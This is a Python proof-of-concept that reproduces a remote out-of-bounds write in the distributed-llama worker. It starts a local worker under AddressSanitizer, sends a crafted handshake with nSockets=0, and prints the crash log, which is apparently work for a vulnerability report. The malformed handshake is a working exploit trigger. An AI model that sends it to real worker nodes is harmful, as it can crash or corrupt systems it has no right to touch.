#!/usr/bin/env python3
"""PoC: distributed-llama worker remote OOB write via nSockets=0 handshake."""
import os
import socket
import struct
import subprocess
import time

PORT = 19990
env = dict(os.environ)
env["ASAN_OPTIONS"] = "abort_on_error=1:detect_leaks=0:halt_on_error=1"

with open("worker_nsockets0.log", "w") as log:
    proc = subprocess.Popen(
        ["./dllama", "worker", "--port", str(PORT)],
        stdout=log,
        stderr=subprocess.STDOUT,
        env=env,
    )
    time.sleep(1.0)
    s = socket.create_connection(("127.0.0.1", PORT), timeout=3)
    # NnUint is uint32_t, little endian: nSockets = 0, nodeIndex = 0
    s.sendall(struct.pack("<II", 0, 0))
    s.close()
    try:
        rc = proc.wait(timeout=10)
    except subprocess.TimeoutExpired:
        proc.kill()
        rc = "timeout-killed"

print("worker exit code:", rc)
with open("worker_nsockets0.log", "r", errors="replace") as f:
    data = f.read()
print("--- worker log tail ---")
print(data[-7000:])
